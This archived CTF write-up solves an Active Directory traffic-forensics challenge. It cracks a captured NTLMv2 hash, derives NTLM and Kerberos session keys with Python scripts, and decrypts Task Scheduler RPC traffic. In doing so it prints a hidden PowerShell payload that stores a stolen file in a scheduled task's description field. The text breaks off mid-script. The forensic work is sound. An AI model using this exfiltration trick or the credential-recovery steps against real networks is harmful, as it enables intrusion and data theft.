---
title: SUCTF2026 WriteUp
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2026/03/suctf2026-writeup
published_at: '2026-03-23'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- Active Directory
summary: 随便写写抄抄,LLM还是太厉害了
license: 版权归原作者所有
content_hash: sha256:f7805fb034f01355be5d355276aa320673c31d706748bafe758db91b6ebfcb4f
---

> **原文标题**：SUCTF2026 WriteUp
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2026/03/suctf2026-writeup>
> **发布日期**：2026-03-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

随便写写抄抄,LLM还是太厉害了

## MISC

### SU_LightNovel

量大管饱的域流量(前面的部分和去年的 AD 流量一样),但是从协议分析看下来这次的多了很多 `TaskSchedule` 的流量的部分,主要分为三条线

![image.png](./images/01.webp)

```
tcp.stream == 1：47354 -> 49667,NTLM + TaskSchedule
tcp.stream == 5：34338 -> 49667,kanna.seto 的 Kerberos + TaskSchedule
tcp.stream == 10：33980 -> 49667,Administrator 的 Kerberos + TaskSchedule
```

首先还是从 NTLMv2 hash 入手

```bash
tshark -r .\suctf-ad.pcapng -Y "frame.number==21 || frame.number==23" -T fields -e frame.number -e ntlmssp.ntlmserverchallenge -e ntlmssp.auth.domain -e ntlmssp.auth.username -e ntlmssp.auth.ntresponse

21      e9b597a6e03a5122
23              wire.com        kanna.seto      c4ec074163bee82d9f829d1aa22de1850101000000000000402a64de67addc01393769656779706e000000000200080057004900520045000100080044004300300031000400100077006900720065002e0063006f006d0003001a0044004300300031002e0077006900720065002e0063006f006d000500100077006900720065002e0063006f006d0007000800402a64de67addc010900120063006900660073002f0044004300300031000000000000000000
```

然后爆破能得到密码为 `taylorswift<3`

![image.png](./images/02.webp)

然后这里从第一条线分析,这里写脚本确实难度不低(于是直接找 ai 了,感慨啊 gpt5.4 真厉害)

```python
import argparse
import csv
import subprocess
from collections import defaultdict
from dataclasses import dataclass
from pathlib import Path
from typing import Iterable

from Cryptodome.Cipher import ARC4
from impacket import ntlm

TSHARK = r"C:\Program Files\Wireshark\tshark.exe"

@dataclass
class Packet:
    frame: int
    src: str
    srcport: int
    pkt_type: int
    flags: int
    frag_len: int
    auth_len: int
    call_id: int
    opnum: str
    pad_len: int
    first_frag: bool
    last_frag: bool
    encrypted_stub: bytes
    verifier: bytes

def tshark_tsv(args: Iterable[str]) -> list[list[str]]:
    cmd = [TSHARK, *args]
    result = subprocess.run(cmd, check=True, capture_output=True, text=True, encoding="utf-8")
    rows = []
    for line in result.stdout.splitlines():
        if not line.strip():
            continue
        rows.append(line.split("\t"))
    return rows

def hex_to_bytes(value: str) -> bytes:
    return bytes.fromhex(value.replace(":", "").strip()) if value.strip() else b""

def parse_packets(pcap: Path, stream: int) -> list[Packet]:
    rows = tshark_tsv(
        [
            "-r",
            str(pcap),
            "-Y",
            f"tcp.stream=={stream} && dcerpc.cn_call_id",
            "-T",
            "fields",
            "-E",
            "header=n",
            "-E",
            "separator=\t",
            "-e",
            "frame.number",
            "-e",
            "ip.src",
            "-e",
            "tcp.srcport",
            "-e",
            "dcerpc.pkt_type",
            "-e",
            "dcerpc.cn_flags",
            "-e",
            "dcerpc.cn_frag_len",
            "-e",
            "dcerpc.cn_auth_len",
            "-e",
            "dcerpc.cn_call_id",
            "-e",
            "dcerpc.opnum",
            "-e",
            "dcerpc.auth_pad_len",
            "-e",
            "dcerpc.cn_flags.first_frag",
            "-e",
            "dcerpc.cn_flags.last_frag",
            "-e",
            "dcerpc.encrypted_stub_data",
            "-e",
            "ntlmssp.verf.body",
        ]
    )
    packets = []
    for row in rows:
        row += [""] * (14 - len(row))
        packets.append(
            Packet(
                frame=int(row[0]),
                src=row[1],
                srcport=int(row[2]),
                pkt_type=int(row[3]),
                flags=int(row[4], 16),
                frag_len=int(row[5]),
                auth_len=int(row[6]),
                call_id=int(row[7]),
                opnum=row[8],
                pad_len=int(row[9] or "0"),
                first_frag=row[10] == "1",
                last_frag=row[11] == "1",
                encrypted_stub=hex_to_bytes(row[12]),
                verifier=hex_to_bytes(row[13]),
            )
        )
    return packets

def get_auth_values(pcap: Path, auth_frame: int, challenge_frame: int) -> dict[str, str]:
    auth_row = tshark_tsv(
        [
            "-r",
            str(pcap),
            "-Y",
            f"frame.number=={auth_frame}",
            "-T",
            "fields",
            "-E",
            "header=n",
            "-E",
            "separator=\t",
            "-e",
            "ntlmssp.auth.domain",
            "-e",
            "ntlmssp.auth.username",
            "-e",
            "ntlmssp.auth.lmresponse",
            "-e",
            "ntlmssp.auth.ntresponse",
            "-e",
            "ntlmssp.auth.sesskey",
            "-e",
            "ntlmssp.negotiateflags",
        ]
    )[0]
    challenge_row = tshark_tsv(
        [
            "-r",
            str(pcap),
            "-Y",
            f"frame.number=={challenge_frame}",
            "-T",
            "fields",
            "-E",
            "header=n",
            "-E",
            "separator=\t",
            "-e",
            "ntlmssp.ntlmserverchallenge",
        ]
    )[0]
    return {
        "domain": auth_row[0],
        "user": auth_row[1],
        "lmresponse": auth_row[2],
        "ntresponse": auth_row[3],
        "enc_session_key": auth_row[4],
        "flags": auth_row[5],
        "server_challenge": challenge_row[0],
    }

def derive_session_keys(password: str, auth: dict[str, str]) -> dict[str, bytes | int]:
    flags = int(auth["flags"], 16)
    lmresponse = hex_to_bytes(auth["lmresponse"])
    ntresponse = hex_to_bytes(auth["ntresponse"])
    server_challenge = hex_to_bytes(auth["server_challenge"])
    ntproof = ntresponse[:16]

    response_key_nt = ntlm.NTOWFv2(auth["user"], password, auth["domain"])
    session_base_key = ntlm.hmac_md5(response_key_nt, ntproof)
    key_exchange_key = ntlm.KXKEY(flags, session_base_key, lmresponse, server_challenge, password, b"", b"", True)
    exported_session_key = ARC4.new(key_exchange_key).decrypt(hex_to_bytes(auth["enc_session_key"]))

    return {
        "flags": flags,
        "session_base_key": session_base_key,
        "key_exchange_key": key_exchange_key,
        "exported_session_key": exported_session_key,
        "client_sign": ntlm.SIGNKEY(flags, exported_session_key, "Client"),
        "server_sign": ntlm.SIGNKEY(flags, exported_session_key, "Server"),
        "client_seal": ntlm.SEALKEY(flags, exported_session_key, "Client"),
        "server_seal": ntlm.SEALKEY(flags, exported_session_key, "Server"),
    }

def decrypt_packets(packets: list[Packet], keys: dict[str, bytes | int], client_ip: str) -> list[dict]:
    client_handle = ARC4.new(keys["client_seal"])
    server_handle = ARC4.new(keys["server_seal"])
    client_seq = 0
    server_seq = 0
    results = []

    for packet in packets:
        if not packet.encrypted_stub:
            continue
        from_client = packet.src == client_ip
        handle = client_handle if from_client else server_handle
        seq = client_seq if from_client else server_seq

        plain = handle.decrypt(packet.encrypted_stub)
        checksum_plain = handle.decrypt(packet.verifier[:8]) if len(packet.verifier) >= 8 else b""
        seq_wire = int.from_bytes(packet.verifier[8:12], "little") if len(packet.verifier) >= 12 else None

        if packet.pad_len:
            plain = plain[:-packet.pad_len]

        results.append(
            {
                "packet": packet,
                "from_client": from_client,
                "seq_expected": seq,
                "seq_wire": seq_wire,
                "checksum_plain": checksum_plain,
                "plain": plain,
            }
        )

        if from_client:
            client_seq += 1
        else:
            server_seq += 1

    return results

def group_calls(records: list[dict]) -> list[dict]:
    groups = []
    current = None
    for record in records:
        packet = record["packet"]
        key = (record["from_client"], packet.call_id)
        if current is None or current["key"] != key or packet.first_frag:
            current = {
                "key": key,
                "opnum": packet.opnum,
                "frames": [],
                "data": bytearray(),
                "dir": "client" if record["from_client"] else "server",
            }
            groups.append(current)
        current["frames"].append(packet.frame)
        current["data"].extend(record["plain"])
        if packet.last_frag:
            current = None
    return groups

def extract_ascii(data: bytes, min_len: int = 6) -> list[str]:
    out = []
    buf = []
    for b in data:
        if 32 <= b <= 126:
            buf.append(chr(b))
        else:
            if len(buf) >= min_len:
                out.append("".join(buf))
            buf = []
    if len(buf) >= min_len:
        out.append("".join(buf))
    return out

def extract_utf16le(data: bytes, min_len: int = 4) -> list[str]:
    out = []
    i = 0
    while i < len(data) - 1:
        chars = []
        start = i
        while i < len(data) - 1:
            lo = data[i]
            hi = data[i + 1]
            if hi == 0 and 32 <= lo <= 126:
                chars.append(chr(lo))
                i += 2
            else:
                break
        if len(chars) >= min_len:
            out.append("".join(chars))
        if i == start:
            i += 1
    return out

def write_outputs(outdir: Path, records: list[dict], groups: list[dict], keys: dict[str, bytes | int]) -> None:
    outdir.mkdir(parents=True, exist_ok=True)

    summary_path = outdir / "summary.txt"
    with summary_path.open("w", encoding="utf-8") as fh:
        fh.write("exported_session_key=" + keys["exported_session_key"].hex() + "\n")
        fh.write("client_sign=" + keys["client_sign"].hex() + "\n")
        fh.write("client_seal=" + keys["client_seal"].hex() + "\n")
        fh.write("server_sign=" + keys["server_sign"].hex() + "\n")
        fh.write("server_seal=" + keys["server_seal"].hex() + "\n\n")

        for record in records:
            packet = record["packet"]
            fh.write(
                f"frame={packet.frame} dir={'C2S' if record['from_client'] else 'S2C'} "
                f"call_id={packet.call_id} opnum={packet.opnum or '-'} "
                f"seq_expected={record['seq_expected']} seq_wire={record['seq_wire']} "
                f"plain_len={len(record['plain'])}\n"
            )
            fh.write("checksum_plain=" + record["checksum_plain"].hex() + "\n\n")

        fh.write("\nGrouped calls\n")
        for index, group in enumerate(groups, start=1):
            data = bytes(group["data"])
            fh.write(
                f"\n[{index}] dir={group['dir']} call_id={group['key'][1]} opnum={group['opnum']} "
                f"frames={group['frames']} len={len(data)}\n"
            )
            ascii_hits = extract_ascii(data)
            utf16_hits = extract_utf16le(data)
            if ascii_hits:
                fh.write("ASCII:\n")
                for item in ascii_hits[:20]:
                    fh.write("  " + item + "\n")
            if utf16_hits:
                fh.write("UTF16:\n")
                for item in utf16_hits[:40]:
                    fh.write("  " + item + "\n")

    manifest_path = outdir / "groups.csv"
    with manifest_path.open("w", encoding="utf-8", newline="") as fh:
        writer = csv.writer(fh)
        writer.writerow(["index", "dir", "call_id", "opnum", "frames", "length", "bin_file"])
        for index, group in enumerate(groups, start=1):
            data = bytes(group["data"])
            name = f"group_{index:02d}_{group['dir']}_call{group['key'][1]}_op{group['opnum'] or 'na'}.bin"
            (outdir / name).write_bytes(data)
            writer.writerow([index, group["dir"], group["key"][1], group["opnum"], ",".join(map(str, group["frames"])), len(data), name])

def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--pcap", default="suctf-ad.pcapng")
    parser.add_argument("--stream", type=int, default=1)
    parser.add_argument("--auth-frame", type=int, default=23)
    parser.add_argument("--challenge-frame", type=int, default=21)
    parser.add_argument("--client-ip", default="192.168.183.132")
    parser.add_argument("--password", default="taylorswift<3")
    parser.add_argument("--outdir", default="stream1_out")
    args = parser.parse_args()

    pcap = Path(args.pcap)
    auth = get_auth_values(pcap, args.auth_frame, args.challenge_frame)
    keys = derive_session_keys(args.password, auth)
    packets = parse_packets(pcap, args.stream)
    records = decrypt_packets(packets, keys, args.client_ip)
    groups = group_calls(records)
    write_outputs(Path(args.outdir), records, groups, keys)

    print("exported_session_key", keys["exported_session_key"].hex())
    print("group_count", len(groups))
    for index, group in enumerate(groups, start=1):
        data = bytes(group["data"])
        ascii_hits = extract_ascii(data)
        utf16_hits = extract_utf16le(data)
        print(
            f"[{index}] dir={group['dir']} call_id={group['key'][1]} opnum={group['opnum']} "
            f"frames={group['frames']} len={len(data)} ascii={len(ascii_hits)} utf16={len(utf16_hits)}"
        )
        for item in utf16_hits[:5]:
            print("  utf16", item)
        for item in ascii_hits[:5]:
            print("  ascii", item)

if __name__ == "__main__":
    main()
```

能得到如下的结果,以 XML 形式保存的定时任务

```xml
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.3" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Description>UEsDBBQAAQAIA.....      <URI>\gsmIqwfB</URI>
  </RegistrationInfo>
  <Principals>
    <Principal id="LocalSystem">
      <UserId>S-1-5-18</UserId>
      <RunLevel>HighestAvailable</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <ExecutionTimeLimit>PT1M</ExecutionTimeLimit>
    <Hidden>true</Hidden>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <IdleSettings>
      <Duration>PT10M</Duration>
      <WaitTimeout>PT1H</WaitTimeout>
      <StopOnIdleEnd>true</StopOnIdleEnd>
      <RestartOnIdle>false</RestartOnIdle>
    </IdleSettings>
    <UseUnifiedSchedulingEngine>true</UseUnifiedSchedulingEngine>
  </Settings>
  <Triggers>
    <CalendarTrigger>
      <StartBoundary>2015-07-15T20:35:13</StartBoundary>
      <ScheduleByDay>
        <DaysInterval>1</DaysInterval>
      </ScheduleByDay>
    </CalendarTrigger>
  </Triggers>
  <Actions Context="LocalSystem">
    <Exec>
      <Command>powershell.exe</Command>
      <Arguments>-NonInteractive -enc JAB0AGEAcgBn.......      </Exec>
  </Actions>
```

然后这里对两段密文解 Base64 得到 ZIP 和脚本

![image.png](./images/03.webp)

```powershell
$target_file = "C:\hint.zip"
$encryptionKey = [System.Convert]::FromBase64String("7mLnyC9VW9IZ8opOl7ouNQ==")
function ConvertTo-Base64($byteArray) {
    [System.Convert]::ToBase64String($byteArray)
}

function ConvertFrom-Base64($base64String) {
    [System.Convert]::FromBase64String($base64String)
}

function Encrypt-Data($key, $data) {
    $aesManaged = New-Object System.Security.Cryptography.AesManaged
    $aesManaged.Mode = [System.Security.Cryptography.CipherMode]::CBC
    $aesManaged.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
    $aesManaged.Key = $key
    $aesManaged.GenerateIV()
    $encryptor = $aesManaged.CreateEncryptor()
    $utf8Bytes = [System.Text.Encoding]::UTF8.GetBytes($data)
    $encryptedData = $encryptor.TransformFinalBlock($utf8Bytes, 0, $utf8Bytes.Length)
    $combinedData = $aesManaged.IV + $encryptedData
    return ConvertTo-Base64 $combinedData
}

function Decrypt-Data($key, $encryptedData) {
    $aesManaged = New-Object System.Security.Cryptography.AesManaged
    $aesManaged.Mode = [System.Security.Cryptography.CipherMode]::CBC
    $aesManaged.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
    $combinedData = ConvertFrom-Base64 $encryptedData
    $aesManaged.IV = $combinedData[0..15]
    $aesManaged.Key = $key
    $decryptor = $aesManaged.CreateDecryptor()
    $encryptedDataBytes = $combinedData[16..$combinedData.Length]
    $decryptedDataBytes = $decryptor.TransformFinalBlock($encryptedDataBytes, 0, $encryptedDataBytes.Length)
    return [System.Text.Encoding]::UTF8.GetString($decryptedDataBytes)
}
function DownloadByPs($taskname){
    $task = Get-ScheduledTask -TaskName $taskname -TaskPath \;
    # Check if file exists
    if (Test-Path -Path $target_file) {
        try {
            # Read file content and encrypt it, then save it to task description
            # Check if file is larger than 1MB
            $fileInfo = Get-Item $target_file
            if ($fileInfo.Length -gt 1048576) {
                $result = "[-] File is too large."
            }else{
                $result = Get-Content -Path $target_file -Encoding Byte
            }
        } catch {
            $result = $_.Exception.Message
        }
    }else{
        $result = "[-] File not exists."
    }
    $b64result = ConvertTo-Base64 $result
    $task.Description = $b64result
    Set-ScheduledTask $task
}
function DownloadByCom($taskname){
    $taskPath = "\"
    $scheduler = New-Object -ComObject Schedule.Service
    $scheduler.Connect()
    try {
        $folder = $scheduler.GetFolder($taskPath)
        $result = ""
        $task = $folder.GetTask($taskname)
        $definition = $task.Definition
        # Check if file exists
        if (Test-Path -Path $target_file) {
            try {
                # Read file content and encrypt it, then save it to task description
                # Check if file is larger than 1MB
                $fileInfo = Get-Item $target_file
                if ($fileInfo.Length -gt 1048576) {
                    $result = "[-] File is too large."
                }else{
                    $result = Get-Content -Path $target_file -Encoding Byte
                }
            } catch {
                $result = $_.Exception.Message
            }
        }else{
            $result = "[-] File not exists."
        }
        $b64result = ConvertTo-Base64 $result
        $definition.RegistrationInfo.Description = $b64result
        $user = $task.Principal.UserId
        $folder.RegisterTaskDefinition($task.Name, $definition, 6, $user, $null, $task.Definition.Principal.LogonType)
    }catch {
        Write-Error "Failed.."
    }
    finally {
        [System.Runtime.InteropServices.Marshal]::ReleaseComObject($scheduler) | Out-Null
    }
}
$taskname = "gsmIqwfB"
try {
    DownloadByPs($taskname)
}catch{
    DownloadByCom($taskname)
}
[Environment]::Exit(0)
```

这里通过账户密钥解密压缩包得到一个含 hint.jpeg(用不上)和一个的 hint,然后到第二条线

```powershell
$ tshark.exe -r .\suctf-ad.pcapng -Y "frame.number==874 || frame.number==876 || frame.number==878 || frame.number==2574 || frame.number==2576" -V | Select-String -Pattern "TaskSchedulerService|Auth type|Auth level|SPNEGO|Kerberos|KRB5|GSS-API"

    [Protocols in frame: eth:ethertype:ip:tcp:dcerpc:spnego:spnego-krb5]
    Ctx Item[1]: Context ID:0, TaskSchedulerService, 32bit NDR
        Abstract Syntax: TaskSchedulerService V1.0
            Interface: TaskSchedulerService UUID: 86d35949-83c9-4044-b424-db363231fd0c
    Auth Info: SPNEGO, Packet privacy, AuthContextId(79231)
        Auth type: SPNEGO (9)
        Auth level: Packet privacy (6)
        GSS-API Generic Security Service Application Program Interface
            OID: 1.3.6.1.5.5.2 (SPNEGO - Simple Protected Negotiation)
                        MechType: 1.2.840.48018.1.2.2 (MS KRB5 - Microsoft Kerberos 5)
                    krb5_blob […]: 6082054906092a864886f71201020201006e82053830820534a003020105a10302010ea20703050020000000a382047c6182047830820474a0030201
05a10a1b08574952452e434f4da220301ea003020102a11730151b04686f73741b0d646330312e776972652e636f6da382043d
                        KRB5 OID: 1.2.840.113554.1.2.2 (KRB5 - Kerberos 5)
                        krb5_tok_id: KRB5_AP_REQ (0x0001)
                        Kerberos
                                        name-type: kRB5-NT-SRV-INST (2)
    [Protocols in frame: eth:ethertype:ip:tcp:dcerpc:spnego:spnego-krb5]
    Auth Info: SPNEGO, Packet privacy, AuthContextId(79231)
        Auth type: SPNEGO (9)
        Auth level: Packet privacy (6)
        GSS-API Generic Security Service Application Program Interface
                    supportedMech: 1.2.840.48018.1.2.2 (MS KRB5 - Microsoft Kerberos 5)
                    krb5_blob […]: 6f8189308186a003020105a10302010fa27a3078a003020112a271046fc09ee0854ebe14420977ade3b4961352cbad9d86fe79829f1d2932f27de938
32b9d0d8876263cbfc50c1268e6f36fb92896b44875c92f9d8fdf1c77534d1fcb9099397391bf55dac71e2ac8bdb99d756ff58
                        Kerberos
    [Protocols in frame: eth:ethertype:ip:tcp:dcerpc:spnego:spnego-krb5]
    Ctx Item[1]: Context ID:0, TaskSchedulerService, 32bit NDR
        Abstract Syntax: TaskSchedulerService V1.0
            Interface: TaskSchedulerService UUID: 86d35949-83c9-4044-b424-db363231fd0c
    Auth Info: SPNEGO, Packet privacy, AuthContextId(79231)
        Auth type: SPNEGO (9)
        Auth level: Packet privacy (6)
        GSS-API Generic Security Service Application Program Interface
                    krb5_blob: 6f5b3059a003020105a10302010fa24d304ba003020112a24404420a966368cec1ab7571070c96e9c8f78e97ef79c8a182beaa9e52642cc23b989b79d036
8b6c5fdcee9ef35659e9d526fb8201e9d9e61b8f923acc741aa3e3a7ce4231
                        Kerberos
    [Protocols in frame: eth:ethertype:ip:tcp:dcerpc:spnego-krb5:spnego-krb5]
    Auth Info: SPNEGO, Packet privacy, AuthContextId(79231)
        Auth type: SPNEGO (9)
        Auth level: Packet privacy (6)
        GSS-API Generic Security Service Application Program Interface
            krb5_blob: 050407ff0010001c00000000194033183a29dcb27a9bd7739931722cd77a1272fb2da86af030316583872d2989b89589b2437c6a833e1a05d6b6ca5379a44189ce45
599a00018fc4588685d6
                krb5_tok_id: KRB_TOKEN_CFX_WRAP (0x0405)
                krb5_cfx_flags: 0x07, AcceptorSubkey, Sealed, SendByAcceptor
                krb5_filler: ff
                krb5_cfx_ec: 16
                krb5_cfx_rrc: 28
                krb5_cfx_seq: 423637784
                krb5_sgn_cksum: 3a29dcb27a9bd7739931722cd77a1272fb2da86af030316583872d2989b89589b2437c6a833e1a05d6b6ca5379a44189ce45599a00018fc4588685d6
    [Protocols in frame: eth:ethertype:ip:tcp:dcerpc:spnego-krb5:spnego-krb5]
    Auth Info: SPNEGO, Packet privacy, AuthContextId(79231)
        Auth type: SPNEGO (9)
        Auth level: Packet privacy (6)
        GSS-API Generic Security Service Application Program Interface
            krb5_blob: 050406ff0008001c00000000000002d679e603f2ce4927cf3a6ad36f883a0dfcfb656142f5439ab4445e3711ceacb2b3d0421887d9ba1f68e3b84795e70136089334
19d1
                krb5_tok_id: KRB_TOKEN_CFX_WRAP (0x0405)
                krb5_cfx_flags: 0x06, AcceptorSubkey, Sealed
                krb5_filler: ff
                krb5_cfx_ec: 8
                krb5_cfx_rrc: 28
                krb5_cfx_seq: 726
                krb5_sgn_cksum: 79e603f2ce4927cf3a6ad36f883a0dfcfb656142f5439ab4445e3711ceacb2b3d0421887d9ba1f68e3b84795e7013608933419d1
```

能知道前三个包绑定的仍然是 `TaskSchedulerService`, `GSS-API` 里协商的是 `MS KRB5/Kerberos5` 而后续两个包已经被解析成 `SchRpcRegisterTask/SchRpcRun`,然后下一步就是搜索 kerberos 的包(`kanna.seto`)

```powershell
tshark -r .\suctf-ad.pcapng -Y "kerberos" -T fields -e frame.number -e tcp.stream -e tcp.srcport -e tcp.dstport -e kerberos.msg_type -e kerberos.padata_type -e kerberos.cname_string -e kerberos.sname_string

- 859/860：AS-REQ / AS-REP
- 868/869：TGS-REQ / TGS-REP
- 874/876/878：Kerberos 认证的 RPC bind 流量
```

```powershell
tshark.exe -r .\suctf-ad.pcapng -Y "frame.number==860" -V | Select-String -Pattern "msg-type|padata-type|salt|etype|cipher"

        msg-type: krb-as-rep (11)
            PA-DATA pA-ETYPE-INFO2
                padata-type: pA-ETYPE-INFO2 (19)
                        ETYPE-INFO2-ENTRY
                            etype: eTYPE-AES256-CTS-HMAC-SHA1-96 (18)
                            salt: WIRE.COMKanna.Seto
                etype: eTYPE-AES256-CTS-HMAC-SHA1-96 (18)
                cipher […]: 18ab76ad7740cdf5ce48b4f285e5718247f0162e9b30d82cc49e745c3a803bf03e7440b08ec808bd5c449d3b8b9e21bbcf0b6bd0dd4a62bc2000f259f9b1aab
60995529a812c5fcfee44f1d03dc2ca38389de7186df50759f1c8e16204905c01be2ee897c57b05cc93cb9167365f3f4f4
            etype: eTYPE-AES256-CTS-HMAC-SHA1-96 (18)
            cipher […]: 2cb8ce2ba6beae1f63dc0f00a5f3ed1f2151d4c755ebb941c47e916aabb3aff2947f4e3c7edec6e425494f932faa31a834505cb4bc7e38fc4d474d6d9d4491b8a4d
b4c1fc18557a50691eb8e1abedf9e2277c42e97d5c353ce4fe826ff9953235e88a2158ba35abbce19f4a43a54d34a1
```

能知道 `salt: WIRE.COMKanna.Seto`,然后可以直接去算 AES 的 key

```python
from impacket.krb5 import crypto
password = 'taylorswift<3'
salt = 'WIRE.COMKanna.Seto'
key = crypto.string_to_key(18, password, salt, None)
print(key.contents.hex())

#1ebf62851842b93e4b095f8474a905a4fc4d315796202540019d86e6570b8ca8
```

该密钥先用于离线解开 AS-REP,再进一步解出 TGS-REP,并最终恢复 frame 876 中 AP-REP 携带的 RPC subkey,然后这里因为我们不知道密码就搓一个制造 keytab 的脚本

```python
import argparse
from pathlib import Path
from struct import pack
from time import time

from impacket.krb5.keytab import Keytab

def counted(data: bytes) -> bytes:
    return pack("!H", len(data)) + data

def build_entry(
    principal: str,
    realm: str,
    key_hex: str,
    etype: int,
    kvno: int,
    timestamp: int,
    name_type: int,
) -> bytes:
    components = [component.encode("utf-8") for component in principal.split("/")]
    body = b""
    body += pack("!H", len(components))
    body += counted(realm.encode("utf-8"))
    for component in components:
        body += counted(component)
    body += pack("!L", name_type)
    body += pack("!L", timestamp)
    body += pack("!B", kvno & 0xFF)

    key_bytes = bytes.fromhex(key_hex)
    body += pack("!H", etype)
    body += counted(key_bytes)
    body += pack("!L", kvno)

    return pack("!l", len(body)) + body

def main() -> None:
    parser = argparse.ArgumentParser(description="Build a minimal MIT keytab from known key material.")
    parser.add_argument("--realm", required=True)
    parser.add_argument("--principal", action="append", required=True)
    parser.add_argument("--key-hex", required=True)
    parser.add_argument("--etype", type=int, default=18)
    parser.add_argument("--kvno", type=int, default=2)
    parser.add_argument("--timestamp", type=int, default=int(time()))
    parser.add_argument("--name-type", type=int, default=1)
    parser.add_argument("--out", required=True)
    args = parser.parse_args()

    blob = pack("!H", 0x0502)
    for principal in args.principal:
        blob += build_entry(
            principal=principal,
            realm=args.realm,
            key_hex=args.key_hex,
            etype=args.etype,
            kvno=args.kvno,
            timestamp=args.timestamp,
            name_type=args.name_type,
        )

    out_path = Path(args.out)
    out_path.write_bytes(blob)

    keytab = Keytab.loadFile(str(out_path))
    print("out", out_path)
    print("entry_count", len(keytab.entries))
    keytab.prettyPrint()

if __name__ == "__main__":
    main()
```

然后使用可以得到 subkey

```powershell
tshark -r .\suctf-ad.pcapng   -o kerberos.decrypt:TRUE -o kerberos.file:.\kanna.keytab -Y "frame.number==876" -T fields -e kerberos.keyvalue -e kerberos.keytype

6c729591c51fd38f4c462d74566eeb4a40a4511a9c85bc81232e737a98d8d1f2        18
```

然后用脚本解密定时任务可以拿到 cert.zip

```python
import argparse
import base64
import hashlib
import re
import subprocess
from bisect import bisect_right
from dataclasses import dataclass
from pathlib import Path
from typing import Iterable
from xml.etree import ElementTree as ET

from Cryptodome.Cipher import AES
from Cryptodome.Util.Padding import unpad
from impacket.krb5 import crypto
from impacket.krb5.gssapi import GSSAPI_AES256

DEFAULT_TSHARK = r"C:\Program Files\Wireshark\tshark.exe"
TASK_XML_MARKER = "<?xml".encode("utf-16le")
TASK_XML_END_MARKER = "</Task>".encode("utf-16le")
TASK_XML_NS = {"ts": "http://schemas.microsoft.com/windows/2004/02/mit/task"}

@dataclass
class Fragment:
    frame: int
    first_frag: bool
    last_frag: bool
    encrypted_stub_data: bytes
    krb5_blob: bytes
    auth_pad_len: int
    auth_type: int
    auth_level: int
    auth_ctx_id: int

@dataclass
class TcpSegment:
    frame: int
    seq: int
    payload: bytes

def tshark_tsv(tshark: str, args: Iterable[str]) -> list[list[str]]:
    cmd = [tshark, *args]
    result = subprocess.run(cmd, check=True, capture_output=True, text=True, encoding="utf-8")
    rows = []
    for line in result.stdout.splitlines():
        if not line.strip():
            continue
        rows.append(line.split("\t"))
    return rows

def normalize_hex(value: str) -> str:
    return value.replace(":", "").replace(",", "").strip()

def hex_to_bytes(value: str) -> bytes:
    cleaned = normalize_hex(value)
    return bytes.fromhex(cleaned) if cleaned else b""

def first_non_empty(values: list[str]) -> str:
    for value in values:
        cleaned = value.strip()
        if cleaned:
            return cleaned
    raise ValueError("expected a non-empty tshark field")

def get_ap_rep_subkey(tshark: str, pcap: Path, keytab: Path, frame: int) -> crypto.Key:
    rows = tshark_tsv(
        tshark,
        [
            "-r",
            str(pcap),
            "-o",
            "kerberos.decrypt:TRUE",
            "-o",
            f"kerberos.file:{keytab}",
            "-Y",
            f"frame.number=={frame}",
            "-T",
            "fields",
            "-e",
            "kerberos.keyvalue",
            "-e",
            "kerberos.keytype",
        ],
    )
    if not rows:
        raise ValueError(f"frame {frame} not found when extracting AP-REP subkey")

    keyvalue = normalize_hex(first_non_empty(rows[0]))
    if not keyvalue:
        raise ValueError("failed to recover encAPRepPart_subkey via tshark")

    keytype = 18
    for value in rows[0][1:]:
        value = value.strip()
        if value:
            keytype = int(value)
            break

    return crypto.Key(keytype, bytes.fromhex(keyvalue))

def get_register_fragments(
    tshark: str,
    pcap: Path,
    stream: int,
    call_id: int,
    opnum: int,
) -> list[Fragment]:
    stream_segments = get_stream_segments(tshark, pcap, stream)
    if not stream_segments:
        raise ValueError("no TCP payloads found for the target stream")

    for endpoint_pair, segments in stream_segments.items():
        stream_bytes, frame_marks = reassemble_tcp_segments(segments)
        fragments = extract_register_fragments_from_stream(
            stream_bytes,
            frame_marks,
            call_id,
            opnum,
        )
        if fragments:
            return fragments

    directions = ", ".join(f"{src}->{dst}" for src, dst in stream_segments)
    raise ValueError(
        f"no register-task request fragments found in stream {stream}; checked directions: {directions}"
    )

def get_stream_segments(tshark: str, pcap: Path, stream: int) -> dict[tuple[int, int], list[TcpSegment]]:
    rows = tshark_tsv(
        tshark,
        [
            "-r",
            str(pcap),
            "-Y",
            f"tcp.stream=={stream} && tcp.len>0",
            "-T",
            "fields",
            "-e",
            "frame.number",
            "-e",
            "tcp.srcport",
            "-e",
            "tcp.dstport",
            "-e",
            "tcp.seq_raw",
            "-e",
            "tcp.payload",
        ],
    )

    grouped_segments: dict[tuple[int, int], list[TcpSegment]] = {}
    for row in rows:
        row += [""] * (5 - len(row))
        frame = int(row[0])
        src_port = int(row[1])
        dst_port = int(row[2])
        seq = int(row[3])
        payload = hex_to_bytes(row[4])
        if not payload:
            continue
        grouped_segments.setdefault((src_port, dst_port), []).append(
            TcpSegment(frame=frame, seq=seq, payload=payload)
        )

    return grouped_segments

def reassemble_tcp_segments(segments: list[TcpSegment]) -> tuple[bytes, list[tuple[int, int]]]:
    if not segments:
        raise ValueError("cannot reassemble an empty TCP direction")

    segments = sorted(segments, key=lambda segment: (segment.seq, segment.frame))
    base_seq = segments[0].seq
    assembled = bytearray()
    frame_marks: list[tuple[int, int]] = []

    for segment in segments:
        start = segment.seq - base_seq
        overlap = len(assembled) - start
        if overlap < 0:
            raise ValueError(f"missing TCP bytes before frame {segment.frame}")
